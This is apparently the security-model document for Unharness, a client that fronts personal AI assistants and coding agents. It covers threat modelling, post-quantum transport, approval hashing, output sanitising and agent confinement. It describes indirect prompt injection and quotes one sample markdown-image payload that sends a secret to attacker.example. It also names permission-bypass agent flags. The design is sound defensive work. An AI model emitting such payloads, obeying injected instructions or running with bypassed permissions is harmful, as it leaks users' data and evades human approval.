# Security Model

Unharness fronts high-trust personal assistants that read calendars, mail, messages, notes, and
supervise coding agents. Security is enforced in code and protocol invariants—never by UI hiding or
prompt instructions alone.

## 1. Threat Model

Primary threats considered in design:

1. **Indirect prompt injection** arriving via emails, messages, web pages, notes, or tool outputs
   attempting to exfiltrate data or credentials, execute XSS inside the client, or disguise what an
   approval will do.
2. **Credential & token leakage** via browser URLs, proxy access logs, third-party scripts/CDNs, or
   compromised push relays.
3. **Approval TOCTOU & replay races** across multiple connected devices (phone + desktop).
4. **Cross-user / household data bleed** when multiple household members run assistants on shared
   server hardware.
5. **Network eavesdropping** on local or remote connections, including harvest-now-decrypt-later
   threats.

## 2. Transport & Post-Quantum Readiness

- **HTTPS / TLS 1.3 mandatory for all non-loopback endpoints.** The client refuses plaintext `http://`
  for any host other than `127.0.0.1`, `[::1]`, or `localhost`.
- **Private network first:** Deploy behind Tailscale Serve / WireGuard private HTTPS rather than
  exposing personal agent endpoints to the public internet.
- **Post-quantum key exchange & primitives:**
    - Terminate TLS with **hybrid post-quantum key exchange (`X25519MLKEM768`)** and use
      **`mlkem768x25519-sha256`** KEX on SSH tunnels between containerized agents and host MCP
      bridges. Do not count a WireGuard or Tailscale tunnel toward post-quantum protection; hybrid
      TLS end to end is the required layer.
    - Browser JavaScript cannot observe the negotiated TLS group, so the client cannot enforce this.
      It is a deployment property: verify it with a hybrid-only TLS 1.3 handshake probe (offering
      only group `0x11ec` / `X25519MLKEM768`). The conformance runner implements this probe natively
      over TCP (so it does not depend on an external OpenSSL 3.5 binary; macOS ships LibreSSL) and
      reports a classical-only `https://` target as a failure.
    - All symmetric primitives, bearer tokens, pairing codes, and approval hashes use **>=256-bit**
      security (`SHA-256`, 256-bit CSPRNG tokens, AES-256-GCM / ChaCha20-Poly1305 where symmetric
      encryption is applied).
    - _Documented external constraint (Web Push):_ Browser Web Push (RFC 8291/8292) mandates
      classical P-256 ECDH / ECDSA VAPID keys and 128-bit `aes128gcm` payload encryption. Unharness
      keeps push payloads **content-free doorbells** so no private message text or credentials
      traverse classical-only push relays. Notification text, when a device opts in, is sealed
      separately under a per-device AES-256-GCM key (§6), so its confidentiality never rests on that
      envelope.
    - _Intentional omission (WebAuthn passkeys in PWA):_ Even though RFC 9964 standardized ML-DSA
      for COSE/WebAuthn, iOS Safari + Apple Passwords still emits classical ES256 platform passkeys,
      and WebAuthn adds origin-bound Relying Party state that cannot span cross-origin backends.
      USP intentionally omits WebAuthn; the PWA uses hold-to-approve friction on `risk: "high"`
      cards, while the optional native SwiftUI client (`apps/ios`) can use iOS 26+ CryptoKit
      `SecureEnclave.MLDSA65` behind Face ID (`.biometryCurrentSet`) for hardware post-quantum
      biometric confirmation.
    - _Documented operator opt-in (Live Voice WebRTC):_ Browser WebRTC (`transport: "webrtc"`)
      carries call audio directly to a third-party provider over classical DTLS-SRTP and reveals the
      client IP address through ICE. Measured on physical iPhone WebKit (Safari 27.2, both tab and
      Home Screen PWA), `RTCPeerConnection` negotiates DTLS 1.3 (`0xFEFC`,
      `TLS_AES_128_GCM_SHA256`) with `SRTP_AES128_CM_HMAC_SHA1_80`—classical key exchange and
      128-bit SRTP media encryption. Unlike push doorbells, call audio is private content, so this
      is recorded as an **accepted risk**, not a mitigated one. Backends MUST advertise `"webrtc"`
      in `capabilities.live_voice.transports` only when the operator explicitly opts in.
      `transport: "websocket"` keeps the client-to-backend audio hop on hybrid post-quantum TLS
      (`X25519MLKEM768`) and is the only transport that keeps call audio end to end on a
      self-hosted model.

## 3. Authentication & Header-Only SSE

- **Per-device revocable credentials:** Each paired device receives a distinct 256-bit random
  token, stored on the backend only as `SHA-256(token)` and compared in constant time. Losing a
  phone means revoking only that device.
- **Least-privilege scopes:** A credential carries the scopes its pairing code was minted with
  (`read`, `send`, `approve`, and optionally `admin`). Ordinary interactive devices hold `read`,
  `send`, and `approve`—pairing codes do not carry `admin` unless minted with it explicitly. Tokens
  for Shortcuts and scripts hold `send` alone (never `admin`), so a token that leaks from an
  automation tool can submit a prompt but cannot read a thread, acknowledge an escalation, approve
  an action, or manage devices.
- **Device management (`admin` scope) threat model:** A script or XSS executing inside an
  `admin`-scoped device can enumerate paired devices (`GET /devices`), revoke other devices
  including the operator's phone (`DELETE /devices/:device_id`, immediately severing live streams
  and deleting push state), and mint new single-use pairing codes (`POST /devices/pairing-codes`)
  up to its own scopes—potentially enrolling an attacker-controlled device—even when the home
  credential itself is protected in an `HttpOnly` cookie. For this reason, `admin` is strictly
  separate from `approve`: an `approve`-scoped device can only resolve individual server-proposed
  tool invocations bound by `action_hash`, whereas `admin` can mint persistent credentials and
  revoke other devices. Mitigations enforced in protocol and client:
    - Pairing codes omit `admin` unless explicitly requested at mint time; ordinary daily devices
      and all Shortcut/script tokens do not hold `admin`.
    - Minted pairing codes can never exceed the minter's own scopes (`403 forbidden`), stay 256-bit
      single-use with 90-second expiry, are stored hashed at rest, and are rate-limited per device.
    - The client hides the Devices surface entirely without both `capabilities.device_admin` and
      `admin` scope, gates pairing-link generation behind a deliberate gesture, renders QR codes
      locally with zero network requests, and clears the QR and link immediately on expiry or
      whenever the app is hidden.
- **Fail-closed auth boundary:** `POST /usp/v1/pair` is the only unauthenticated `/usp/v1/*`
  endpoint. All other routes—including `GET /usp/v1/info`—return `401 unauthorized` without a valid
  device credential.
- **Pairing links:** A backend mints a single-use, 256-bit pairing code that expires within 90
  seconds and is delivered in a URL **fragment** (`#pair=...`), which never appears in a request
  line or proxy log. The client strips it from history immediately and exchanges it over HTTPS
  `POST /usp/v1/pair`. If the home origin is already paired, the client asks for confirmation before
  replacing the active credential. If the code cannot be exchanged yet—the
  code that does it did not load, or the backend was unreachable or busy—the link or code is kept in
  tab-scoped `sessionStorage` so neither a retry nor a reload needs the link again. It is dropped on
  success, cancellation, or the backend's rejection, and never submitted without the user. A
  secondary backend's pasted link is kept the same way.
- **Cookie for the home backend, bearer for the rest:** The backend that serves the client issues
  a persistent `HttpOnly; Secure; SameSite=Strict` cookie (`Path=/usp`, default 365-day `Max-Age`),
  so even a successful XSS cannot read and exfiltrate the credential and browser/PWA restarts do
  not drop pairing (revocation is always enforced immediately server-side via `revoked_at`).
  Cross-origin backends (and CLI/Shortcuts callers) receive bearer tokens; the client stores
  cross-origin bearer tokens in IndexedDB.
- **Same-site CSRF defense (`*.ts.net`):** Because `ts.net` is on the Public Suffix List, sibling
  hosts on the same tailnet (`a.<tailnet>.ts.net` and `b.<tailnet>.ts.net`) are **same-site** and
  receive `SameSite=Strict` cookies on cross-origin requests. Backends MUST validate exact `Origin`
  (and `Sec-Fetch-Site: same-origin` when present) on all cookie-authenticated requests—and on
  `POST /usp/v1/pair` when `credential: "cookie"` (plus `Content-Type: application/json`, before
  consuming the code)—failing closed on mismatch or when a mutating request omits `Origin`.
- **No tokens in URLs—ever:** Native browser `EventSource` cannot set custom `Authorization`
  headers, which tempts implementations into `?token=...` query strings (leaking into reverse proxy
  logs, referrer headers, and browser history). Unharness uses **`fetch()`-based `ReadableStream`
  SSE** with `Authorization: Bearer ...` headers or the same-origin cookie.
- **Strict CORS allowlisting:** Cross-origin backends must validate exact allowed origins—never
  `Access-Control-Allow-Origin: *` with credentials.

## 4. Approval Integrity (Anti-TOCTOU)

- Every pending approval carries an immutable server-computed `action_hash` over the full bound
  arguments: `SHA-256(tool_name || 0x00 || JCS(args))` (RFC 8785 canonical JSON).

```text
Hash input:   calendar_create\x00{"calendar":"Personal","start":"2026-04-20T15:00:00Z","title":"Dentist"}
action_hash:  sha256:8c4f...  (recomputed on-device from rendered args, echoed on POST /approvals/resolve)
```

- The client recomputes that hash from the exact `args` it renders and refuses to offer approval on
  mismatch. The preview is derived on the device from those bound arguments—never from a
  server-supplied summary alone—so an injected payload cannot hide behind a benign title or a
  truncated preview. Backend-supplied `host_badge` and `warnings` (such as `CROSS-HOST WARNING` or
  `RESTRICTED`) always render in full.
- Resolving an approval requires echoing `action_hash`. The backend verifies the hash, checks
  expiry, consumes the approval atomically once, and broadcasts `approval.resolved` to all connected
  clients. This binds the decision to the displayed content; it is not a signature, and the backend
  remains the trusted executor.
- High-risk (`risk: "high"`) approvals MUST show every field of the bound `args` in full before the
  approve control arms, MUST require deliberate confirmation (**hold-to-approve** in the PWA, or
  hardware Face ID in native SwiftUI), MUST NOT be swept silently into batch approvals without
  explicit individual review, and MUST NOT allow 1-tap resolution directly from a lock-screen
  notification without first opening the app and viewing the bound preview.
- Backend commands (`/name` messages) MUST NOT resolve approvals. An approval by ID or by "approve
  all" text has no hash to verify.

## 5. Untrusted Content & Sandboxed Artifact Rendering

Every string returned by an LLM or tool is treated as untrusted input:

- **Markdown sanitization:** Zero raw HTML pass-through (`rehype-raw` forbidden). Only `https:`,
  `http:`, `mailto:`, `tel:`, and `sms:` links are linkified (`tel:` and `sms:` strictly validate
  phone numbers and reject USSD/MMI `*`/`#` codes); `javascript:`, `data:`, and `vbscript:` links
  are stripped. Links show their destination host, address, or phone number before opening.
- **No remote images:** Markdown images load only from the backend's own artifacts. An image URL is
  the classic prompt-injection exfiltration channel (`![](https://attacker.example/?q=<secret>)`
  leaks on render, with no click), so the client renders remote image references as inert links and
  the PWA CSP blocks remote `img-src`.
- **SVG as images:** SVG artifacts render through `<img src="blob:...">`, where scripts never run.
- **Scriptless HTML artifacts:** HTML renders in an opaque-origin iframe with `sandbox=""` and no
  `allow-same-origin`. A `srcdoc` iframe inherits the parent's CSP, so it can never be more
  permissive than the app itself. Interactive (scripted) HTML artifacts are deferred until they can
  be served from a dedicated sandbox origin with their own CSP.
- **Strict PWA CSP & cross-origin `connect-src` boundary:** The web app ships a
  Content-Security-Policy that blocks inline scripts and all third-party script, font, image, and
  media origins (`img-src 'self' blob:` for SVG artifact previews and `media-src 'self' blob:`
  solely for transient local replay of failed voice recordings before retry/discard). All assets are
  bundled locally. Because browsers intersect `<meta>` and HTTP CSP headers, the built HTML `<meta>`
  tag enforces all non-connect directives (`script-src 'self'`, `style-src 'self'`, `img-src 'self'
blob:`, `media-src 'self' blob:`, `font-src 'self'`, `manifest-src 'self'`, `worker-src 'self'`,
  `frame-src 'none'`, `object-src 'none'`, `base-uri 'none'`, `form-action 'none'`) while leaving
  `connect-src` enforcement to the HTTP `Content-Security-Policy` response header served by
  `createStaticBundleHandler`. By default the HTTP header enforces `default-src 'none'` and
  `connect-src 'self'` (keeping single-backend installs unchanged). Operators connecting secondary
  cross-origin backends configure an explicit `allowedConnectOrigins` allowlist of exact `https://`
  (or loopback) origins on the home backend; `createStaticBundleHandler` appends each configured
  origin and its `wss://` (or loopback `ws://`) counterpart to `connect-src`, refusing wildcards
  (`*`), bare schemes (`https:`), and non-loopback `http://`. Cross-origin backends enforce exact
  origin allowlisting via the shared `@unharness/protocol/server` CORS helper (`GET, POST, PUT,
PATCH, DELETE, OPTIONS` and `Authorization, Content-Type, Last-Event-ID`; never `*`).

## 6. Content-Free Push & Privacy Ownership

- **Zero plaintext in push relays:** Push payloads contain only opaque wake metadata (`kind`,
  `backend_id`, `session_id`, `target_id`, `urgency`, optional `tag`, `expires_at`, `badge`) and
  fixed generic notification strings. Content is fetched directly from the user's backend over
  private HTTPS once the client wakes.
- **Sealed previews:** A device that wants notification text generates a 256-bit key, stores the
  32-byte key in IndexedDB (importing it on demand as a non-extractable AES-GCM key in the service
  worker rather than persisting a structured-cloned `CryptoKey`, because iOS WebKit wraps IndexedDB
  `CryptoKey`s under a Keychain item with default `kSecAttrAccessibleWhenUnlocked` that cannot be
  unwrapped during locked-screen push wakes), and registers it once with its push subscription over
  the hybrid TLS session. The backend seals a short title and body with AES-256-GCM under a fresh
  96-bit random nonce, with the doorbell metadata as associated data so a preview cannot be spliced
  onto another doorbell. Relays hold only ciphertext, and a recorded push stays sealed even if the
  classical Web Push envelope is later broken. Verified on iOS Home Screen PWAs with the backend
  unreachable. The key is deleted with the subscription or the device. Previews are off unless the
  device registers a key.
- **Native distribution needs a relay:** APNs accepts pushes only from the app publisher's key. A
  self-built app with a personal `.p8` key needs no relay; a publicly distributed native client
  needs a stateless doorbell relay, which would see only the same content-free metadata and sealed
  ciphertext.
- **Zero telemetry:** Unharness never phones home, sends crash reports to third parties, or loads
  external analytics/CDNs.
- **Clean local teardown:** Removing a backend calls `DELETE /usp/v1/devices/current`, unsubscribes
  push, and purges its credential, preview key, and IndexedDB messages/artifacts locally.

## 7. Household & Multi-User Isolation

Unharness does **not** attempt software multi-tenancy inside a single agent runtime. Household
segregation is enforced at the **OS / container boundary**:

- Run **one container per household member** with isolated `.state/` volumes, separate API keys,
  distinct device credentials, and strictly scoped MCP tool endpoints.
- Each member's Unharness client connects only to their own container URL—guaranteeing neither
  prompt injection nor UI bugs can cross personal or restricted-work boundaries.

## 8. Coding-Agent Bridge Security Model (`packages/bridge`)

When `packages/bridge` exposes local coding agents over USP, it bridges an untrusted LLM loop onto
a developer workstation. Every invariant below is enforced in bridge code, never by UI hiding or
agent prompt instructions:

- **Raw-input approval hashing:** For every ACP `session/request_permission` (or any future adapter
  with permission prompts), the bridge computes
  `action_hash = SHA-256(tool_name || 0x00 || JCS(raw_input))` over the agent's complete merged raw
  tool input—never a title or summary—and preserves each option's `kind` (`allow_once`,
  `allow_always`, `reject_once`, `reject_always`). Batch approvals (`POST /approvals/resolve` with
  multiple items) reject `allow_always` options and never sweep unreviewed `risk: "high"` requests.
- **Fail-closed permission-mode policy:** The bridge NEVER launches an agent in a permission-bypass
  mode (such as Claude `auto` / `--dangerously-skip-permissions`, Codex `--yolo` / full-auto, or
  equivalent) unless the operator explicitly enables it for that agent in the bridge configuration
  file. During the ACP spike, Claude Code defaulted to `mode: "auto"` when not constrained; the
  bridge must explicitly set the configured safe permission mode at session start. Because Pi
  executes tools without per-call permission prompts, enabling the Pi RPC adapter requires an
  explicit operator opt-in (`allow_unprompted_tools: true`), and Pi sessions advertise
  `capabilities.approvals: false` so clients never imply per-call approval gating.
- **Working-directory root confinement:** Operators declare an explicit list of allowed workspace
  roots in bridge config. Every root and target directory is canonicalized via `realpath` at
  startup and again before spawning any child process; `..` traversal, relative paths, and symlinks
  resolving outside an allowed root are rejected fail-closed. Clients select workspaces exclusively
  by opaque backend-declared `context_id` values in `POST /sessions` and never transmit raw
  filesystem paths.
- **Operator-configured `exec` argv (no shell interpolation):** The text-only `exec` adapter spawns
  only the exact `argv` array declared in operator config (`shell: false`, no `/bin/sh -c`). User
  prompts are piped exclusively to child `stdin`—never interpolated into command-line arguments or
  environment variables—and `stdout` is ANSI-stripped and byte-bounded.
- **Non-goals and credential boundary:** The bridge exposes zero terminal-emulator endpoints, zero
  arbitrary shell execution routes, and zero workspace file-browser or file-edit routes (ACP client
  `fs/*` and `terminal/*` capabilities are never advertised). Agent provider credentials (API keys,
  OAuth tokens, keychain entries) stay on the bridge host, child processes inherit only an
  operator-configured environment allowlist, and neither USP events nor the optional content-free
  attention webhook ever carry host credentials or plaintext secrets.

## 9. Live Voice Security Boundaries

Live Voice puts a realtime voice model in front of the durable agent without relaxing any USP
security invariant:

- **Content-bound approvals stay screen-only:** Spoken "approve" MUST NEVER resolve
  `approval.requested`. When an approval arrives mid-call, the backend injects `speakable` context
  prompting the user to review and confirm in the **Needs You** dock (where `action_hash` is
  recomputed and verified on-device). Spoken "deny" or answers to non-approval `question.requested`
  prompts may be permitted per backend policy and record `resolved_by` as the call.
- **Actions accepted only on finalized user speech turns:** Tool outputs and agent replies reach
  the voice model as backend-injected context. Because that text is untrusted (e.g. mail or web
  content), a voice model allowed to delegate on injected context would turn indirect prompt
  injection into user-authored turns. The `LiveCallController` accepts actions (`delegate`, `steer`,
  cancel, answer) **only** in the response to a finalized user speech turn and rejects any action
  emitted in a response triggered by injected context.
- **Voice context is a backend-authored egress channel:** Every string injected as `commentary` or
  `speakable` leaves for the configured voice provider. The backend is the sole author of injected
  context—emitting bounded, artifact-aware summaries and never raw tool output—and applies its own
  data-classification policy before injection (for example, withholding restricted-host content
  from third-party cloud voice providers).
- **Preserved same-origin `connect-src 'self'` and ticket-based WebSocket auth:** Live Voice
  signaling and `websocket` audio stay strictly same-origin so the PWA CSP (`connect-src 'self'`)
  never loosens to third-party origins. Because browsers cannot set `Authorization` on WebSockets
  and credentials never appear in URLs, `POST /sessions/:id/live/calls` mints a single-use 256-bit
  `audio_ticket` stored only as `SHA-256(audio_ticket)` (30-second TTL). The server validates exact
  `Origin` on the HTTP Upgrade, requires the ticket as the first JSON frame within 5 seconds,
  consumes it atomically in constant time, and closes the socket (`4401`) on any failure.
- **Classical WebRTC opt-in vs. hybrid-PQ-TLS WebSocket audio:** As noted in §2, `webrtc` to a
  third-party provider uses classical DTLS-SRTP and exposes the client IP through ICE, so backends
  advertise `"webrtc"` only on explicit operator opt-in. `websocket` keeps client audio on the
  same-origin hybrid post-quantum TLS (`X25519MLKEM768`) channel and supports self-hosted local
  models with zero third-party audio egress.
- **Runaway-cost & lock hygiene:** The backend enforces a single active live call per session with
  clean transfer (`live.ended` with `reason: "transferred"`), ICE/WebSocket disconnect watchdogs,
  a silence idle timeout, and a hard maximum call duration.
